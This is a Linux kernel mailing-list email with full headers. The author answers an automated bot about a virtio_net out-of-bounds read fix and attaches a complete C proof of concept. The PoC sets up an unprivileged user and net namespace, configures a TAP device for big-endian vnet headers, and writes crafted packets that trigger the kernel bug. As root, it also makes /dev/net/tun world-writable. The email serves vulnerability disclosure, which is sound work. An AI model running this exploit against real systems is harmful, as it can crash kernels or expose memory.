Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.215.169
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1798053419;
	b=RuAIfxRzxo6C5MLTKVUBTL0tSNjGXtz0v2cyTwNDoVH5Y6PRXJD5T2CA9gUuD+pD4AMX
	 fUk+t0GcdolRS1UiqpVo2VHEKfJhl8Ius8beo4QFbvbVR9WX4keg3r/ZLEjD0jo1Xy8C+
	 mPMCzxQt/Aq6pf/lHoR8mYImSBLYWaE94FZn2OjX4C7GAdthZLyxA/clHmljvxqviCNQE
	 aP9Fn8o6fsMwbB1Pou+1uepScMWKM9HtdeiM99w8EqJ/USTmWVFi9fMtX81ZOcmu2nmAD
	 fkHSG0lspuxzfhQa8fwYLlE8fZmylqAVS6xZZZo3XfugQKGDpSLPq7pyQztZbg2klCA==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798053419;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:
	 MIME-Version:References:In-Reply-To:From:Date:X-Gm-Features:
	 Message-ID:Subject:To:Cc:Content-Type:Content-Transfer-Encoding;
	bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
	b=g600HToB+NxR4YoGCIW6fHkQlucj6nSN/09T8NaaXwVoFeEU6tVx5c+Qapd8Y6ujLvKL
	 Y9wZYD+cpILnSH4o6YkHZg205u+SIM1q6LDNZLVlzizCguAmMBcdTI6OtWqfEQMB+vVrA
	 orarRj+TLvMOh6xB2j3WjpVbBANZMZaumBMiBOth+Ot52RG4laVIGOV8vXZtXeMU7ERUA
	 1pBewF4PvVfJg0qzo2wYASCskwQsWuzaBz7qawdTS9Q/uBezuSwFnKOdVClEs+6X/518o
	 T4zarmi+HMToYhEr867IB8mbDyyLBM73TWP+vg6zKogIxRFP44ntir1XdzWwKoL4n7A==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=asu.edu;
	spf=pass smtp.mailfrom=asu.edu;
	dkim=pass header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=jLdNRcxo;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.215.169
Received: from mail-pg1-f169.google.com (mail-pg1-f169.google.com [209.85.215.169])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 0FD00606A31F
	for <stable@vger.kernel.org>; Wed, 23 Dec 2026 19:16:58 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 0FD00606A31F
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=asu.edu
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=asu.edu
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=jLdNRcxo
Received: by mail-pg1-f169.google.com with SMTP id 41be03b00d2f7-ce1b8d16c31so1156939a12.1
        for <stable@vger.kernel.org>; Wed, 23 Dec 2026 11:16:58 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1798053418; cv=none;
        d=google.com; s=arc-20260327;
        b=roCPCdVVi0GzVcUEm5nj3fuRdwvImg6wDBnlvQRZzuYjrMmem2YS+Uz+8GIawf4NaE
         vpkQQmCiikH//PqO1lcUzsnlgEIJE+eX3zvnS8EkGs9gwxNEKOHzQcN9uAe99F++uact
         jFTOTzQHTGaXcjp+NQGkhCa/ySJjj3FCOhnNXbOpu2yG4pMyTD/n55bC5kr6I0r7FDUj
         07ltES4SKrve2EPpPC3O3qu0SUHMKQQ7lJWYnHfdTtT2URS638lvRxN0/Pe7GeSpEGxQ
         IHBvKI6R1hGNFYY2yEpJXDZQ/OLdKMZKpsT4g+vHsMMmwe+zQUEzFbR6a4OEUI7Op6aN
         Mm/w==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=content-transfer-encoding:cc:to:subject:message-id:date:from
         :in-reply-to:references:mime-version:dkim-signature;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        fh=pxgAcf2/Koaor6T9wheDAE1Z/zJXL8gGhDiUlggU96A=;
        b=iJoMw75zgeQv11tDgYsS75ipuaSPi9R4SifIEpUB4rfpP0nSRcmiyWEXoI5VXLpR48
         mKr3iZDdwb7LXX61TXJlEzoxdTxA7mpL2QIrE0hnLd6lWH16AMvpk8qxpnv8PVE8e06e
         +VdGGAx81cpRMplf4cPhC80cyF0NeYpfWqR922hUBTukbQMsF4mlZCHUQqpBnljykEjZ
         4tzGQoCV0RcwdvUoXaVu7aqHU6ruthncm8VAu9bA+wjKHMSHGU6+dCHjdXSylBHq7r3u
         Zgqeu9sd2Oxon8GnhPOzi77oRfjrxXofagX2czAnMyImZiq+jbWAD7BLxZLLm04AAagp
         +ZSw==;
        darn=vger.kernel.org
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=asu.edu; s=google; t=1798053418; x=1798658218; darn=vger.kernel.org;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:from:to:cc:subject
         :date:message-id:reply-to:content-type;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        b=jLdNRcxoisLMRL1W5azBPCsJ+2ha1UY0FsZTYQwss+EMnoumTdp16nyLqgMBQH28Tp
         6XurL16QfkykqhOpCS6e2jdsLHULe8bEL3pPQgjUd0x1qELjxpcDTCwJaIO8JZz74P/z
         CYw39a+y6m8uq87PtG9VU1fEK4MDUDGzOYiojgtqAbGrszEi1yXUtR9OFGqmpqREl7e7
         aBEdgTVIC2Y4tXtpGCeqolMUnYbpbBooXeRRDFckzQ+ybFgXdKJql85kojylHu+XXAxD
         AYgRFzhjBkpvAbjkEjYQ0USKD+NDs7/hG5B4iQfluIip8oVN9JufEKCdevAqkhmCrGOx
         oKjg==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798053418; x=1798658218;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:x-gm-gg
         :x-gm-message-state:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=1TQ8BTZEGw0syvq5iNUs25FHnDxsd9j/CtGW64DEga0=;
        b=Yf2+jrpG4pPrhveQTdHHJxDv1zjlzWsp33w8Exyg5aP816RBKKbNBRpzLL3EW4tiCD
         Xw5SwE7dmEERAAZwOScO0eTQMpmA3xX0XfQsjJBXmF0sjoXZ5XM4ao85JJ8LSOT9iuOh
         R2wF/dKon/K0fUSJUZtYvs1Ea/KJpOOWPGYXghSQBBDNbOgjlgCzbwLQ0btZjf2eHD1a
         HN9JOy9/fR8b+Rnp8vjdlLZjz/1poBQ42wlK0A2fIj4dxAv83u6GQOfZ0atJlchleNzv
         UtfgF0tH4qk/OVSpeJr6o8Ee7GO3JVYfwIRR5f7FQk70s1lqrnuaYhaLkJwEFAb8QqW9
         ph+w==
X-Forwarded-Encrypted: i=1; AL+hErH/ZKLU7tNQ4HNoAsc+dzmoFFmPrAvtMpVj+n5OPZNanCvXhqwBhG5BhUiK5ag3UDi7cbRHtI8=@vger.kernel.org
X-Gm-Message-State: AB4q+uGDkiRpijP2Ld0KUMUUpxFQNEUddTxT1D5KvpZIYtmrdziVOT6B
	i2Qyz8FN4r5FvbEX7XwIq1esJQlHBBHU+XELiJpmIElTpehOuUr7RqV/8/IPyAUL4Ubkr0/WDM4
	EDKODSPoJKoW0MI1anL+10fYNdRO1/0nz3633j9aQ
X-Gm-Gg: AZFdTZdn65cgbU8s8zxvdD0b6ykLLALDACRjDnQtCrs5N4rUSCB8rOxAlRFyhNDmN8+
	EXPlS5oGgtJur0KGZBt/f/P//0S6EhLg4Hq5EBGqkvDbIdHm61N/LKBtyfHGPNCh7giP+onsxm+
	DOk5aG65WAZyZ9AcUkNBamhU5oGOYW6ToYSfcPfBrqNEiXCG8edtYfo6eClMRMjwCGNNZCZbRk5
	h/gODjtysPTt7IZ67LPghO1Vpw4rqHdbXXEMHzB4UxyJCzSJlR0XWCpT2NgiLRQYbU2Kze3X117
	LmuvrQTm6ehOw+wOUkr0xyBqyRLpUYHTmuqilZU10p8hEzyOPj2A4anQW++1y/hGjjH3rUTcQHe
	RTa/EojjaJw4BVldjBaTX6kVjhjWM7km+2ZquHzd/1c0E9E8dciWoVN1OwsVwOe2w2l60YCBz8M
	9EbG0ZHVvlx3y4
X-Received: by 2002:a05:6a20:94ca:b0:426:5005:f8dd with SMTP id
 adf61e73a8af0-430e01b591fmr6525642637.82.1798053418253; Wed, 23 Dec 2026
 11:16:58 -0800 (PST)
X-Mailing-List: stable@vger.kernel.org
List-Id: <stable.vger.kernel.org>
List-Post: <mailto:stable@vger.kernel.org>
List-Help: <mailto:stable+help@vger.kernel.org>
List-Subscribe: <mailto:stable+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:stable+unsubscribe@vger.kernel.org>
List-Owner: <mailto:stable+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
References: <20261223190548.3010183-1-xmei5@asu.edu> <179805299173.3287.4822257327324137465@kernel.org>
In-Reply-To: <179805299173.3287.4822257327324137465@kernel.org>
From: Xiang Mei <xmei5@asu.edu>
Date: Wed, 23 Dec 2026 12:16:47 -0700
X-Gm-Features: Aa3M54qnTTAk9EKZM74mGttlzLiR2uXBORMsHgTulkxul9TETfWzzS1yMvkskU4
Message-ID: <CAPpSM+SjQeBNpgALGG3vKsGUeu5Koawv10t_=4ChE08O6J2PUg@mail.gmail.com>
Subject: Re: [PATCH net] net: virtio: fix out-of-bounds read in virtio_net_hdr_tnl_to_skb()
To: netdev-bot+sinfo@kernel.org
Cc: "Michael S . Tsirkin" <mst@redhat.com>, Jason Wang <jasowangio@gmail.com>, 
	=?UTF-8?Q?Eugenio_P=C3=A9rez?= <eperezma@redhat.com>, 
	Xuan Zhuo <xuanzhuo@linux.alibaba.com>, netdev@vger.kernel.org, 
	virtualization@lists.linux.dev, linux-kernel@vger.kernel.org, 
	co+f9eeccae9ffdde11@bugs.sh, stable@vger.kernel.org
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

On Wed, Dec 23, 2026 at 12:09=E2=80=AFPM <netdev-bot+sinfo@kernel.org> wrot=
e:
>
> Hi!
>
> This is an automated message. This series looks like a fix, but its
> commit messages seem to be missing some information:
>
>  - How the issue was discovered, e.g. hit in production, hit during
>    development, syzbot report, manual code inspection, LLM or static
>    analysis tool scan.
>

Hi maintainers,

This issue is hit with a PoC generated by agents on a recent stock
kernel (fe6ff8d5d675c01793b9f051d16055dd4aa75244). I traced the cause
of the bug and wrote the patch with an LLM's help.

The patch compiles with no complaints and stops the crash against the
original PoC.

The PoC is attached to this email for your reference. Please let me
know if it's not the proper way to share the PoC. The intended crash
is attached to the commit message.

Thanks,
Xiang

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <grp.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/types.h>

#define TUNSETIFF        _IOW('T', 202, int)
#define TUNSETVNETHDRSZ  _IOW('T', 216, int)
#define TUNSETVNETLE     _IOW('T', 220, int)
#define TUNSETVNETBE     _IOW('T', 222, int)

#define IFF_TAP_       0x0002
#define IFF_NO_PI_     0x1000
#define IFF_VNET_HDR_  0x4000

struct ifreq_ {
char  name[16];
short flags;
char  pad[22];
};

#define VNET_HDR_SZ 24

#define VIRTIO_NET_HDR_F_NEEDS_CSUM        1
#define VIRTIO_NET_HDR_GSO_UDP_L4          5
#define VIRTIO_NET_HDR_GSO_UDP_TUNNEL_IPV4 0x20


#define CSUM_START_B0 0xff
#define CSUM_START_B1 0x0d
#define CSUM_START_LE ((CSUM_START_B1 << 8) | CSUM_START_B0)  /* 3583  */
#define CSUM_START_BE ((CSUM_START_B0 << 8) | CSUM_START_B1)  /* 65293 */

/* csum_offset bytes {0x06, 0x00}: LE =3D 6 =3D=3D offsetof(struct udphdr, =
check),
 * which the SKB_GSO_UDP_L4 branch of __virtio_net_hdr_to_skb() insists on.
 * BE =3D 0x0600 =3D 1536 and only inflates the demanded hdr_len. */
#define CSUM_OFF_B0 0x06
#define CSUM_OFF_B1 0x00
#define CSUM_OFF_BE ((CSUM_OFF_B0 << 8) | CSUM_OFF_B1)        /* 1536 */

/* __tun_vnet_hdr_get() recomputes hdr_len in the caller's (big-endian) ord=
er
 * and refuses the write unless that many payload bytes follow. */
#define MIN_FRAME (CSUM_START_BE + CSUM_OFF_BE + 2)           /* 66831 */
#define FRAME_LEN (MIN_FRAME + 9)                             /* 66840 */

#define OUTER_TH 34  /* ETH_HLEN + sizeof(struct iphdr) */

static unsigned char pkt[VNET_HDR_SZ + FRAME_LEN];

static void build(unsigned int inner_nh)
{
unsigned char *h =3D pkt, *f =3D pkt + VNET_HDR_SZ, *ip, *udp;

memset(pkt, 0, sizeof(pkt));

/* ---- vnet header ---- */
h[0]  =3D VIRTIO_NET_HDR_F_NEEDS_CSUM;
h[1]  =3D VIRTIO_NET_HDR_GSO_UDP_L4 | VIRTIO_NET_HDR_GSO_UDP_TUNNEL_IPV4;
h[2]  =3D 0x00; h[3] =3D 0x00;            /* hdr_len: max()'d away */
h[4]  =3D 0x10; h[5] =3D 0x27;            /* gso_size, LE =3D 10000 */
h[6]  =3D CSUM_START_B0; h[7] =3D CSUM_START_B1;
h[8]  =3D CSUM_OFF_B0;   h[9] =3D CSUM_OFF_B1;
h[20] =3D OUTER_TH & 0xff;  h[21] =3D (OUTER_TH >> 8) & 0xff;
h[22] =3D inner_nh & 0xff;  h[23] =3D (inner_nh >> 8) & 0xff;

/* ---- frame: eth / ipv4 / udp, so virtio_net_tnl_offsets_ok() agrees
*      the outer transport header really sits at OUTER_TH ---- */
memset(f, 0xaa, 6);
memset(f + 6, 0xbb, 6);
f[12] =3D 0x08; f[13] =3D 0x00;            /* ETH_P_IP */

ip =3D f + 14;
ip[0] =3D 0x45;                          /* v4, ihl 5 */
ip[2] =3D ((FRAME_LEN - 14) >> 8) & 0xff;
ip[3] =3D (FRAME_LEN - 14) & 0xff;
ip[6] =3D 0x00; ip[7] =3D 0x00;            /* frag_off =3D 0: not a fragmen=
t */
ip[8] =3D 64;                            /* ttl */
ip[9] =3D 17;                            /* IPPROTO_UDP */
ip[12] =3D 10; ip[13] =3D 0; ip[14] =3D 0; ip[15] =3D 1;
ip[16] =3D 10; ip[17] =3D 0; ip[18] =3D 0; ip[19] =3D 2;

udp =3D f + OUTER_TH;
udp[0] =3D 0x12; udp[1] =3D 0x34;
udp[2] =3D 0x12; udp[3] =3D 0x35;
udp[4] =3D 0x00; udp[5] =3D 0x08;

memset(f + OUTER_TH + 8, 0x41, FRAME_LEN - OUTER_TH - 8);
}

static int wr(const char *path, const char *val)
{
int fd =3D open(path, O_WRONLY);
int r;

if (fd < 0)
return -1;
r =3D write(fd, val, strlen(val));
close(fd);
return r < 0 ? -1 : 0;
}


static void become_unprivileged(void)
{
char buf[64];
uid_t uid =3D 1000;
gid_t gid =3D 1000;
struct stat st;


if (stat("/dev/net/tun", &st) =3D=3D 0) {
printf("[*] /dev/net/tun mode %04o uid %u\n",
     st.st_mode & 07777, st.st_uid);
if ((st.st_mode & 0666) !=3D 0666 && geteuid() =3D=3D 0) {
if (chmod("/dev/net/tun", 0666) =3D=3D 0)
printf("[*] chmod 0666 /dev/net/tun (restores the "
     "stock distro udev mode)\n");
}
}

setgroups(0, NULL);
if (setresgid(gid, gid, gid) || setresuid(uid, uid, uid)) {
printf("[-] could not drop privileges: %s\n", strerror(errno));
return;
}
/* setresuid() clears PR_SET_DUMPABLE, which makes /proc/self/* owned by
* root and unwritable for us -- restore it before touching uid_map. */
prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
printf("[+] dropped to uid=3D%d gid=3D%d (no capabilities)\n",
     getuid(), getgid());

if (unshare(CLONE_NEWUSER | CLONE_NEWNET)) {
printf("[-] unshare(CLONE_NEWUSER|CLONE_NEWNET): %s\n",
     strerror(errno));
return;
}
if (wr("/proc/self/setgroups", "deny"))
printf("[-] setgroups: %s\n", strerror(errno));
snprintf(buf, sizeof(buf), "0 %d 1", uid);
if (wr("/proc/self/uid_map", buf))
printf("[-] uid_map: %s\n", strerror(errno));
snprintf(buf, sizeof(buf), "0 %d 1", gid);
if (wr("/proc/self/gid_map", buf))
printf("[-] gid_map: %s\n", strerror(errno));
printf("[+] in new user+net namespace: uid-in-ns=3D%d (real uid outside "
     "the ns is still %d)\n", geteuid(), uid);
}

int main(void)
{
static const unsigned int cand[] =3D {

4032, 4040, 4096, 4160, 4352, 5000, 8000, 16000, 32000, 65273,
};
struct ifreq_ ifr;
int fd, v, r;
unsigned int i;

setvbuf(stdout, NULL, _IONBF, 0);

become_unprivileged();

fd =3D open("/dev/net/tun", O_RDWR);
if (fd < 0) {
printf("[-] open /dev/net/tun: %s\n", strerror(errno));
return 1;
}

memset(&ifr, 0, sizeof(ifr));
strcpy(ifr.name, "tap0");
ifr.flags =3D IFF_TAP_ | IFF_NO_PI_ | IFF_VNET_HDR_;
if (ioctl(fd, TUNSETIFF, &ifr) < 0) {
printf("[-] TUNSETIFF: %s\n", strerror(errno));
return 1;
}
printf("[+] TUNSETIFF ok (%s, TAP|NO_PI|VNET_HDR) "
     "-- ns_capable(net->user_ns, CAP_NET_ADMIN) over the owned netns\n",
     ifr.name);

v =3D VNET_HDR_SZ;
if (ioctl(fd, TUNSETVNETHDRSZ, &v) < 0) {
printf("[-] TUNSETVNETHDRSZ(%d): %s\n", v, strerror(errno));
return 1;
}
printf("[+] TUNSETVNETHDRSZ=3D%d -> tunnel vnet hdr 'negotiated'\n", v);

v =3D 0;
ioctl(fd, TUNSETVNETLE, &v);
v =3D 1;
r =3D ioctl(fd, TUNSETVNETBE, &v);
if (r < 0) {
printf("[-] TUNSETVNETBE: %s\n", strerror(errno));
printf("[-] this kernel is built WITHOUT CONFIG_TUN_VNET_CROSS_LE:\n"
     "    tun_set_vnet_be() returns -EINVAL and\n"
     "    tun_vnet_legacy_is_little_endian() is hard-wired to\n"
     "    virtio_legacy_is_little_endian() =3D=3D true on x86, so the\n"
     "    big-endian vnet-header path is compiled out.\n"
     "    (A big-endian kernel -- s390x etc. -- takes it by default.)\n");
return 1;
}
printf("[+] TUNSETVNETBE=3D1 -> hdr->csum_start is now read big-endian\n");
printf("[*] csum_start bytes {0x%02x,0x%02x}: LE=3D%u (the value "
     "skb_partial_csum_set() bounds), BE=3D%u (the value used as inner_th)\=
n",
     CSUM_START_B0, CSUM_START_B1, CSUM_START_LE, CSUM_START_BE);
printf("[*] frame =3D %d bytes, linear area =3D 3712, skb->head =3D kmalloc=
-4k\n",
     FRAME_LEN);

for (i =3D 0; i < sizeof(cand) / sizeof(cand[0]); i++) {
build(cand[i]);
errno =3D 0;
r =3D write(fd, pkt, sizeof(pkt));
printf("[*] inner_nh=3D%-6u write=3D%d (%s)  -> dereference at "
     "skb->data+%u =3D=3D skb->head+%u\n",
     cand[i], r, r < 0 ? strerror(errno) : "accepted",
     cand[i], cand[i] + 64);
}

printf("[*] done\n");
return 0;
}
```



> Please do not repost the series just to address the above. Instead,
> reply to this email with the missing information, so that reviewers
> can take it into account.
>
> *IMPORTANT*: If you do repost (for other reasons) - please include
> the relevant info in the cover letter or commit messages.
> --
> The evaluation is done by an LLM so it may be wrong, if you think
> that is the case please reply and explain.
